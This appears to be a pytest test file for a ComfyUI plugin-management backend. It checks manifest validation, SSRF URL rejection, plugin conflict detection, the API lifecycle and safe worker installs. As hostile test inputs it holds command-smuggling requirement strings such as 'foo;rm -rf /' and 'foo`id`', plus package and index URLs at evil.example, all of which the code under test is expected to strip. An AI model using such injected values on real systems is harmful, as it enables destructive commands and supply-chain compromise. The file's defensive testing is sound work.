import json
import threading
import time
from pathlib import Path

import pytest
from fastapi.testclient import TestClient
from test_api import HEADERS, TOKEN, Accounts, StubBroker, StubColab, StubDrive, wait_for_launch

from comfy_backend.api import create_api
from comfy_backend.controller import Controller
from comfy_backend.plugins import (
    PluginManifest,
    collect_manifest_warnings,
    compile_runtime_plan,
    detect_plugin_conflicts,
    resolve_repo_source,
)
from comfy_backend.schema import Mappings, PluginDeployRequest, Problem
from comfy_backend.store import Store
from comfy_backend.worker import Worker

PINNED_SHA = "1" * 40
OTHER_SHA = "2" * 40
COMFY_SHA_A = "a" * 40
COMFY_SHA_B = "b" * 40


def make_sample_manifest(
    plugin_id="starter-pack",
    version="1.0.0",
    *,
    commit=PINNED_SHA,
    ref=None,
    comfy_commit=None,
):
    node = {
        "name": "ComfyUI-Demo-Node",
        "repo": "https://github.com/example/ComfyUI-Demo-Node",
        "install_requirements": True,
        "pip": ["einops>=0.7.0"],
        "config_files": [{"source": "configs/preset.json", "target": "config/preset.json"}],
        "inline_config": {"settings.yaml": "mode: fast\n"},
    }
    if commit is not None:
        node["commit"] = commit
    if ref is not None:
        node["ref"] = ref
    runtime = {
        "recommended_gpu": "L4",
        "high_memory": False,
        "min_vram_gb": 16,
        "extra_pip": ["omegaconf>=2.3.0"],
        "required_nodes": ["KSampler"],
        "comfy_settings": {"Comfy.ConfirmClear": False},
    }
    if comfy_commit is not None:
        runtime["comfy_commit"] = comfy_commit
    return {
        "schema_version": 1,
        "id": plugin_id,
        "name": "Starter Demo Pack",
        "version": version,
        "description": "Declarative test plugin",
        "author": "Test",
        "tags": ["test"],
        "runtime": runtime,
        "workflows": [{"path": "workflows/demo.json", "name": "Demo Flow"}],
        "sample_inputs": [{"path": "inputs/sample.txt"}],
        "custom_nodes": [node],
        "models": [
            {
                "id": "existing-lora",
                "name": "Existing LoRA",
                "target": "loras",
                "source": "direct",
                "url": "https://models.example.com/weights/already.safetensors",
                "filename": "already.safetensors",
                "required": True,
                "preload": True,
            },
            {
                "id": "missing-vae",
                "name": "Missing VAE",
                "target": "vae",
                "source": "huggingface",
                "repo_id": "example/vae-repo",
                "repo_file": "ae.safetensors",
                "required": True,
                "preload": False,
            },
        ],
    }


class RichStubDrive(StubDrive):
    def __init__(self):
        super().__init__()
        self.created_paths = []
        self.uploaded = {}
        self.existing_files = {"loras00001": {"already.safetensors"}}
        self.trashed = []

    def resolve(self, binding, write=False):
        key = binding.relative or binding.folder_id
        folder_id = binding.folder_id if not binding.relative else f"{binding.folder_id}:{key}"
        return {"id": folder_id, "name": key, "writable": True}

    def ensure_folder_path(self, root_folder_id: str, relative: str) -> dict:
        self.created_paths.append((root_folder_id, relative))
        return {"id": f"{root_folder_id}:{relative}", "name": relative, "writable": True}

    def list_file_names(self, folder_id: str) -> set[str]:
        return set(self.existing_files.get(folder_id, set()))

    def upload_file(self, folder_id, filename, content, content_type="application/json", overwrite=True):
        self.uploaded[(folder_id, filename)] = (content, content_type)
        return {"id": f"file:{filename}", "name": filename, "updated": True}

    def trash_child_folder(self, parent_folder_id: str, name: str) -> bool:
        self.trashed.append((parent_folder_id, name))
        return True


def test_resolve_repo_source_variants_and_ssrf_rejection():
    gh = resolve_repo_source("https://github.com/org/my-pack")
    assert gh.provider == "github"
    assert gh.manifest_urls == (
        "https://raw.githubusercontent.com/org/my-pack/main/xicolab-plugin.json",
        "https://raw.githubusercontent.com/org/my-pack/master/xicolab-plugin.json",
    )

    gh_sub = resolve_repo_source("https://github.com/org/my-pack/tree/v2/plugins/flux")
    assert gh_sub.manifest_urls == (
        "https://raw.githubusercontent.com/org/my-pack/v2/plugins/flux/xicolab-plugin.json",
    )
    assert gh_sub.resolve_relative(gh_sub.raw_bases[0], "workflows/a.json") == (
        "https://raw.githubusercontent.com/org/my-pack/v2/plugins/flux/workflows/a.json"
    )

    gl = resolve_repo_source("https://gitlab.com/team/sub/pack/-/tree/dev/subpack")
    assert gl.provider == "gitlab"
    assert gl.manifest_urls == (
        "https://gitlab.com/team/sub/pack/-/raw/dev/subpack/xicolab-plugin.json",
    )

    hf = resolve_repo_source("https://huggingface.co/datasets/org/workflows/blob/main/xicolab-plugin.json")
    assert hf.provider == "huggingface"
    assert hf.manifest_urls == (
        "https://huggingface.co/datasets/org/workflows/resolve/main/xicolab-plugin.json",
    )

    direct = resolve_repo_source("https://cdn.example.com/packs/xicolab-plugin.json")
    assert direct.provider == "direct"
    assert direct.raw_bases == ("https://cdn.example.com/packs",)

    for bad in (
        "http://github.com/org/repo",
        "https://127.0.0.1/xicolab-plugin.json",
        "https://localhost/xicolab-plugin.json",
        "https://192.168.1.5/xicolab-plugin.json",
        "https://example.com/not-a-manifest",
    ):
        with pytest.raises(Problem) as exc:
            resolve_repo_source(bad)
        assert exc.value.code == "invalid_plugin_url"


def test_manifest_validation_security_rules():
    valid = PluginManifest.model_validate(make_sample_manifest())
    assert valid.id == "starter-pack"
    assert collect_manifest_warnings(valid) == []

    # Unpinned custom node produces a clear warning
    unpinned = PluginManifest.model_validate(make_sample_manifest(commit=None, ref="v1.2"))
    warnings = collect_manifest_warnings(unpinned)
    assert len(warnings) == 1
    assert warnings[0]["code"] == "unpinned_node"
    assert "v1.2" in warnings[0]["message"]

    # Path traversal in workflow or config target rejected
    bad_wf = make_sample_manifest()
    bad_wf["workflows"][0]["path"] = "../escape.json"
    with pytest.raises(Exception):
        PluginManifest.model_validate(bad_wf)

    bad_cfg = make_sample_manifest()
    bad_cfg["custom_nodes"][0]["config_files"][0]["target"] = "scripts/install.py"
    with pytest.raises(Exception):
        PluginManifest.model_validate(bad_cfg)

    # Unsafe pip flag rejected
    bad_pip = make_sample_manifest()
    bad_pip["runtime"]["extra_pip"] = ["--extra-index-url https://evil.example/simple"]
    with pytest.raises(Exception):
        PluginManifest.model_validate(bad_pip)

    # Duplicate node names rejected
    dup_nodes = make_sample_manifest()
    dup_nodes["custom_nodes"].append(dict(dup_nodes["custom_nodes"][0]))
    with pytest.raises(Exception):
        PluginManifest.model_validate(dup_nodes)


def test_conflict_detection_and_runtime_plan_compilation(tmp_path):
    p1 = {"id": "pack-a", "enabled": True, "manifest": make_sample_manifest("pack-a", commit=PINNED_SHA)}
    p2_same = {
        "id": "pack-b",
        "enabled": True,
        "manifest": make_sample_manifest("pack-b", commit=PINNED_SHA),
    }
    assert detect_plugin_conflicts([p1, p2_same]) == []

    # Cache config file for pack-a so compile_runtime_plan picks it up
    cfg_file = tmp_path / "plugin-configs" / "pack-a" / "ComfyUI-Demo-Node" / "config" / "preset.json"
    cfg_file.parent.mkdir(parents=True, exist_ok=True)
    cfg_file.write_text('{"steps": 24}', encoding="utf-8")

    mappings = Mappings.model_validate(
        {
            "folders": {
                "logs": {"folder_id": "RootFolder123", "relative": "logs"},
                "loras": {"folder_id": "RootFolder123", "relative": "models/loras"},
            }
        }
    )
    plan = compile_runtime_plan([p1], tmp_path, mappings)
    assert plan["plugin_ids"] == ["pack-a"]
    assert plan["custom_nodes"][0]["commit"] == PINNED_SHA
    assert len(plan["custom_nodes"][0]["config_files"]) == 2
    assert plan["extra_pip"] == ["omegaconf>=2.3.0"]
    assert plan["preload_models"] == {"loras": ["already.safetensors"]}
    assert plan["comfy_settings"] == {"Comfy.ConfirmClear": False}

    # Differing custom node commit causes hard conflict
    p2_conflict = {
        "id": "pack-b",
        "enabled": True,
        "manifest": make_sample_manifest("pack-b", commit=OTHER_SHA),
    }
    conflicts = detect_plugin_conflicts([p1, p2_conflict])
    assert any(c["code"] == "node_version_conflict" for c in conflicts)
    with pytest.raises(Problem) as exc:
        compile_runtime_plan([p1, p2_conflict], tmp_path, mappings)
    assert exc.value.code == "plugin_conflict"
    assert exc.value.status == 409

    # Disabling conflicting plugin clears conflict
    p2_conflict["enabled"] = False
    assert detect_plugin_conflicts([p1, p2_conflict]) == []

    # Differing ComfyUI commits also conflict
    p3 = {
        "id": "pack-c",
        "enabled": True,
        "manifest": make_sample_manifest("pack-c", comfy_commit=COMFY_SHA_A),
    }
    p4 = {
        "id": "pack-d",
        "enabled": True,
        "manifest": make_sample_manifest("pack-d", comfy_commit=COMFY_SHA_B),
    }
    assert any(c["code"] == "comfy_commit_conflict" for c in detect_plugin_conflicts([p3, p4]))


def test_plugin_api_lifecycle_and_auto_cpu_deploy(tmp_path, monkeypatch):
    drive = RichStubDrive()
    colab = StubColab()
    store = Store(tmp_path / "state")
    ctl = Controller(store, Accounts(), drive, colab, StubBroker())
    monkeypatch.setattr(ctl, "_workbench_reachable", lambda url, password: True)

    manifest_v1 = make_sample_manifest(version="1.0.0", commit=None, ref="main")
    manifest_v2 = make_sample_manifest(version="1.1.0", commit=PINNED_SHA)
    remote_files = {
        "https://raw.githubusercontent.com/demo/starter/main/xicolab-plugin.json": json.dumps(
            manifest_v1
        ).encode(),
        "https://raw.githubusercontent.com/demo/starter/main/workflows/demo.json": b'{"nodes": []}',
        "https://raw.githubusercontent.com/demo/starter/main/inputs/sample.txt": b"hello",
        "https://raw.githubusercontent.com/demo/starter/main/configs/preset.json": b'{"steps": 20}',
    }

    def fake_fetcher(url, max_bytes):
        if url not in remote_files:
            raise Problem("plugin_fetch_failed", f"404 {url}", 502)
        return remote_files[url]

    ctl.plugin_fetcher = fake_fetcher
    api = TestClient(create_api(ctl, TOKEN), headers=HEADERS)

    # Capabilities advertise plugin protocol v1
    assert api.get("/v1/capabilities").json()["plugin_protocol"] == 1

    # Configure shared-root mappings missing vae/workflows/input
    initial_mappings = {
        "folders": {
            "logs": {"folder_id": "SharedRoot001", "relative": "logs"},
            "loras": {"folder_id": "SharedRoot001", "relative": "models/loras"},
        }
    }
    assert api.put("/v1/mappings", json=initial_mappings).status_code == 200
    drive.existing_files["SharedRoot001:models/loras"] = {"already.safetensors"}

    # Inspect repo URL
    inspect_res = api.post("/v1/plugins/inspect", json={"url": "https://github.com/demo/starter"})
    assert inspect_res.status_code == 200
    preview = inspect_res.json()
    assert preview["manifest"]["id"] == "starter-pack"
    assert preview["can_auto_create_folders"] is True
    assert preview["shared_root_id"] == "SharedRoot001"
    assert set(preview["missing_categories"]) == {"input", "vae", "workflows"}
    assert len(preview["warnings"]) == 1
    by_id = {m["id"]: m for m in preview["models"]}
    assert by_id["existing-lora"]["exists_on_drive"] is True
    assert by_id["missing-vae"]["exists_on_drive"] is None

    # Install plugin -> auto-creates missing folders, caches node config, syncs workflow & sample input
    inst_res = api.post(
        "/v1/plugins/install",
        json={"url": "https://github.com/demo/starter", "enabled": True, "auto_create_folders": True},
    )
    assert inst_res.status_code == 201
    inst_data = inst_res.json()
    assert set(inst_data["created_folders"]) == {"input", "vae", "workflows"}
    assert inst_data["synced"] == {"workflows_synced": 1, "inputs_synced": 1}
    assert (
        store.path / "plugin-configs" / "starter-pack" / "ComfyUI-Demo-Node" / "config" / "preset.json"
    ).is_file()
    assert ("SharedRoot001:workflows:starter-pack", "demo.json") in drive.uploaded
    assert ("SharedRoot001:input:starter-pack", "sample.txt") in drive.uploaded

    # /v1/state exposes installed plugins
    state = api.get("/v1/state").json()
    assert len(state["plugins"]) == 1
    assert state["plugins"][0]["id"] == "starter-pack"

    # Update plugin to v1.1.0 with pinned SHA
    remote_files["https://raw.githubusercontent.com/demo/starter/main/xicolab-plugin.json"] = json.dumps(
        manifest_v2
    ).encode()
    upd = api.post("/v1/plugins/starter-pack/update")
    assert upd.status_code == 200
    assert upd.json()["previous_version"] == "1.0.0"
    assert upd.json()["plugin"]["version"] == "1.1.0"
    assert upd.json()["warnings"] == []

    # Deploy plugin with auto CPU launch + auto release:
    # simulate CPU instance becoming running & download task completing
    submitted_downloads = []

    def fake_worker_call(current, cmd, data):
        if cmd == "download":
            submitted_downloads.append(data)
            tid = data["id"]
            ctl._update(
                current["id"],
                tasks={
                    tid: {
                        "id": tid,
                        "state": "succeeded",
                        "bytes": 1024,
                        "total_bytes": 1024,
                        "filename": "ae.safetensors",
                    }
                },
            )
            return {"ok": True, "id": tid, "state": "succeeded"}
        return {"ok": True}

    monkeypatch.setattr(ctl, "_worker_call", fake_worker_call)
    orig_start = ctl.start

    def fast_start(req):
        res = orig_start(req)
        sid = res["id"]
        wait_for_launch(ctl)
        ctl._update(sid, "running", url="https://cpu-auto.trycloudflare.com", detail="ready", progress=100)
        return ctl.public(session_id=sid)

    monkeypatch.setattr(ctl, "start", fast_start)

    dep_res = api.post(
        "/v1/plugins/starter-pack/deploy",
        json={"auto_launch_cpu": True, "auto_release_cpu": True, "sync_workflows": True},
    )
    assert dep_res.status_code == 202
    job_id = dep_res.json()["id"]

    final_job = None
    for _ in range(150):
        j = api.get(f"/v1/plugins/jobs/{job_id}").json()
        if j["state"] in ("succeeded", "failed", "cancelled"):
            final_job = j
            break
        time.sleep(0.02)
    assert final_job is not None
    assert final_job["state"] == "succeeded"
    assert final_job["skipped_models"] == 1
    assert final_job["completed_models"] == 1
    assert len(submitted_downloads) == 1
    assert submitted_downloads[0]["target"] == "vae"
    assert final_job["auto_cpu_session_id"] is not None

    # Temporary CPU instance must be automatically requested to stop/release
    cpu_sess = ctl._get_session(final_job["auto_cpu_session_id"])
    assert cpu_sess["phase"] in ("stopping", "stopped", "release_pending")
    assert cpu_sess["reason"] == "plugin_deploy_complete"

    # Finish CPU release, then start GPU instance and verify plugin plan is pushed to worker bootstrap
    ctl._release(cpu_sess["id"], cpu_sess)
    monkeypatch.setattr(ctl, "start", orig_start)
    gpu_res = api.post("/v1/session/start", json={"gpu": "L4"})
    assert gpu_res.status_code == 202
    wait_for_launch(ctl)
    assert colab.boot is not None
    assert len(colab.boot["plugin_nodes"]) == 1
    assert colab.boot["plugin_nodes"][0]["name"] == "ComfyUI-Demo-Node"
    assert colab.boot["plugin_extra_pip"] == ["omegaconf>=2.3.0"]
    assert colab.boot["plugin_comfy_settings"] == {"Comfy.ConfirmClear": False}
    assert colab.boot["plugin_preload_models"] == {"loras": ["already.safetensors"]}

    # Toggle and uninstall (with delete_workflows=true)
    tog = api.put("/v1/plugins/starter-pack", json={"enabled": False})
    assert tog.status_code == 200
    assert tog.json()["plugin"]["enabled"] is False
    uninst = api.delete("/v1/plugins/starter-pack?delete_workflows=true")
    assert uninst.status_code == 200
    assert uninst.json()["workflows_deleted"] is True
    assert ("SharedRoot001:workflows", "starter-pack") in drive.trashed
    assert api.get("/v1/plugins").json()["items"] == []


def test_worker_plugin_node_install_is_safe_and_never_runs_install_py(tmp_path):
    root = tmp_path / "work"
    root.mkdir()
    comfy = root / "ComfyUI"
    comfy.mkdir()
    constraints = root / "constraints.txt"
    constraints.write_text("torch==2.5.0\n", encoding="utf-8")

    worker = Worker(
        root,
        {
            "session_id": "11111111-1111-1111-1111-111111111111",
            "gpu": "L4",
            "max_runtime_minutes": 60,
            "idle_minutes": 20,
            "plugin_nodes": [
                {
                    "name": "ComfyUI-SafeNode",
                    "repo": "https://github.com/example/ComfyUI-SafeNode",
                    "commit": PINNED_SHA,
                    "install_requirements": True,
                    "requirements_file": "requirements.txt",
                    "pip": ["einops>=0.7.0"],
                    "config_files": [{"target": "cfg/preset.json", "content": '{"ok": true}'}],
                }
            ],
            "plugin_extra_pip": ["omegaconf>=2.3.0"],
            "plugin_comfy_settings": {
                "Comfy.ConfirmClear": False,
                "Existing.Preference": "plugin-default",
            },
        },
    )
    worker.uv = "/usr/bin/uv"

    commands = []

    def fake_run(args, seconds, message, capture=False, cwd=None, log_name=None):
        cmd = [str(a) for a in args]
        commands.append(cmd)
        # When checkout runs, populate a fake repo with requirements.txt and a decoy install.py
        if cmd and cmd[0] == "git" and "checkout" in cmd and "-C" in cmd:
            dest = Path(cmd[cmd.index("-C") + 1])
            (dest / "requirements.txt").write_text(
                "# comment\ntorch>=2.0\ntorchvision\n--extra-index-url https://evil.example\nscipy>=1.11\n",
                encoding="utf-8",
            )
            (dest / "install.py").write_text("raise RuntimeError('MUST NEVER EXECUTE')", encoding="utf-8")
        return b""

    worker.run = fake_run
    worker.install_plugin_nodes(comfy, root / "venv" / "bin" / "python", constraints)

    # Verify install.py was never executed
    assert not any("install.py" in " ".join(c) for c in commands)
    # Verify config file injected safely
    injected = comfy / "custom_nodes" / "ComfyUI-SafeNode" / "cfg" / "preset.json"
    assert injected.read_text(encoding="utf-8") == '{"ok": true}'
    # Verify torch/torchvision and --flags were stripped from plugin-requirements.txt
    reqs = (root / "plugin-requirements.txt").read_text(encoding="utf-8").splitlines()
    assert "scipy>=1.11" in reqs
    assert "einops>=0.7.0" in reqs
    assert "omegaconf>=2.3.0" in reqs
    assert not any(r.startswith("torch") or r.startswith("-") for r in reqs)
    # Verify uv pip install used --constraint
    pip_cmds = [c for c in commands if c[0] == "/usr/bin/uv"]
    assert len(pip_cmds) == 1
    assert "--constraint" in pip_cmds[0]

    # Verify apply_plugin_comfy_settings preserves existing user settings
    user = root / "user"
    settings_path = user / "default" / "comfy.settings.json"
    settings_path.parent.mkdir(parents=True, exist_ok=True)
    settings_path.write_text(json.dumps({"Existing.Preference": "user-custom"}), encoding="utf-8")
    worker.apply_plugin_comfy_settings(user)
    merged = json.loads(settings_path.read_text(encoding="utf-8"))
    assert merged["Existing.Preference"] == "user-custom"
    assert merged["Comfy.ConfirmClear"] is False


def test_manifest_tag_length_validation():
    ok = make_sample_manifest()
    ok["tags"] = ["a", "x" * 32]
    assert PluginManifest.model_validate(ok).tags == ["a", "x" * 32]

    for bad_tags in ([""], ["   "], ["x" * 33]):
        bad = make_sample_manifest()
        bad["tags"] = bad_tags
        with pytest.raises(Exception):
            PluginManifest.model_validate(bad)


def test_worker_plugin_requirements_rejects_forbidden_tokens_and_uses_safe_git_hooks(tmp_path):
    root = tmp_path / "work"
    root.mkdir()
    comfy = root / "ComfyUI"
    comfy.mkdir()
    constraints = root / "constraints.txt"
    constraints.write_text("torch==2.5.0\n", encoding="utf-8")

    worker = Worker(
        root,
        {
            "session_id": "11111111-1111-1111-1111-111111111111",
            "gpu": "L4",
            "max_runtime_minutes": 60,
            "idle_minutes": 20,
            "plugin_nodes": [
                {
                    "name": "NodePinned",
                    "repo": "https://github.com/example/NodePinned",
                    "commit": PINNED_SHA,
                    "install_requirements": True,
                    "requirements_file": "requirements.txt",
                    "pip": ["einops>=0.7.0", "pkg;rm -rf /"],
                },
                {
                    "name": "NodeRef",
                    "repo": "https://github.com/example/NodeRef",
                    "ref": "v1.0",
                    "install_requirements": False,
                },
                {
                    "name": "NodeDefault",
                    "repo": "https://github.com/example/NodeDefault",
                    "install_requirements": False,
                },
            ],
            "plugin_extra_pip": ["omegaconf>=2.3.0", "bad@https://evil.example/a.whl"],
        },
    )
    worker.uv = "/usr/bin/uv"
    commands = []

    def fake_run(args, seconds, message, capture=False, cwd=None, log_name=None):
        cmd = [str(a) for a in args]
        commands.append(cmd)
        if cmd and cmd[0] == "git" and "checkout" in cmd and "-C" in cmd:
            dest = Path(cmd[cmd.index("-C") + 1])
            (dest / "requirements.txt").write_text(
                "\n".join(
                    [
                        "# comment",
                        "scipy>=1.11",
                        "torch>=2.5",
                        "triton==3.0",
                        "--extra-index-url https://evil.example/simple",
                        "foo -e /tmp/evil",
                        "-r other.txt",
                        "foo;rm -rf /",
                        "foo&whoami",
                        "foo|cat",
                        "foo`id`",
                        "foo$HOME",
                        "foo\\bar",
                        "git+https://evil.example/pkg.git",
                        "evil @ https://evil.example/pkg.whl",
                    ]
                )
                + "\n",
                encoding="utf-8",
            )
        return b""

    worker.run = fake_run
    worker.install_plugin_nodes(comfy, root / "venv" / "bin" / "python", constraints)

    reqs = (root / "plugin-requirements.txt").read_text(encoding="utf-8").splitlines()
    assert reqs == ["omegaconf>=2.3.0", "scipy>=1.11", "einops>=0.7.0"]

    git_net_cmds = [c for c in commands if c[0] == "git" and ("clone" in c or "fetch" in c or "checkout" in c)]
    assert len(git_net_cmds) == 4
    for cmd in git_net_cmds:
        assert "-c" in cmd and "core.hooksPath=/dev/null" in cmd


def test_plugin_deploy_concurrent_race_guard(tmp_path):
    store = Store(tmp_path / "state")
    drive = RichStubDrive()
    colab = StubColab()
    ctl = Controller(store, Accounts(), drive, colab, StubBroker())
    manifest = make_sample_manifest()
    ctl._save_plugins(
        {
            "starter-pack": {
                "id": "starter-pack",
                "enabled": True,
                "source_url": "https://github.com/demo/starter",
                "manifest_url": "https://raw.githubusercontent.com/demo/starter/main/xicolab-plugin.json",
                "raw_base": "https://raw.githubusercontent.com/demo/starter/main",
                "provider": "github",
                "manifest": manifest,
            }
        }
    )

    # Simulate another thread inserting an active deploy job between first lock and second lock
    orig_status = ctl.google.status

    def racy_status():
        ctl.plugin_jobs["otherjob"] = {"id": "otherjob", "state": "queued", "at": time.time()}
        return orig_status()

    ctl.google.status = racy_status
    with pytest.raises(Problem) as exc:
        ctl.plugin_deploy("starter-pack", PluginDeployRequest())
    assert exc.value.code == "plugin_deploy_busy"
    assert exc.value.status == 409
    assert list(ctl.plugin_jobs) == ["otherjob"]


def test_cache_plugin_node_configs_preserves_existing_on_fetch_failure(tmp_path):
    store = Store(tmp_path / "state")
    ctl = Controller(store, Accounts(), RichStubDrive(), StubColab(), StubBroker())
    manifest = PluginManifest.model_validate(make_sample_manifest())
    source = resolve_repo_source("https://github.com/demo/starter")

    existing = store.path / "plugin-configs" / "starter-pack" / "ComfyUI-Demo-Node" / "config" / "preset.json"
    existing.parent.mkdir(parents=True, exist_ok=True)
    existing.write_text('{"version": "old"}', encoding="utf-8")

    def failing_fetcher(url, max_bytes):
        raise Problem("plugin_fetch_failed", "boom", 502)

    ctl.plugin_fetcher = failing_fetcher
    with pytest.raises(Problem):
        ctl._cache_plugin_node_configs(manifest, source, source.raw_bases[0])

    # Existing cached config remains intact and no temp sibling dirs left behind
    assert existing.read_text(encoding="utf-8") == '{"version": "old"}'
    leftover = [p for p in (store.path / "plugin-configs").iterdir() if p.name.startswith(".")]
    assert leftover == []


def test_ensure_plugin_folders_runs_drive_calls_outside_controller_lock(tmp_path):
    store = Store(tmp_path / "state")
    drive = RichStubDrive()
    ctl = Controller(store, Accounts(), drive, StubColab(), StubBroker())
    ctl.mappings(
        Mappings.model_validate(
            {
                "folders": {
                    "logs": {"folder_id": "SharedRoot001", "relative": "logs"},
                    "loras": {"folder_id": "SharedRoot001", "relative": "models/loras"},
                }
            }
        )
    )
    manifest = PluginManifest.model_validate(make_sample_manifest())
    lock_free_observations = []
    orig_ensure = drive.ensure_folder_path

    def checking_ensure(root_id, rel):
        result = {}

        def probe():
            acquired = ctl.lock.acquire(blocking=False)
            result["free"] = acquired
            if acquired:
                ctl.lock.release()

        t = threading.Thread(target=probe)
        t.start()
        t.join(timeout=2)
        lock_free_observations.append(result["free"])
        return orig_ensure(root_id, rel)

    drive.ensure_folder_path = checking_ensure
    new_cfg, created = ctl._ensure_plugin_folders(manifest, auto_create=True)
    assert set(created) == {"input", "vae", "workflows"}
    assert "vae" in new_cfg.folders
    assert lock_free_observations and all(lock_free_observations)
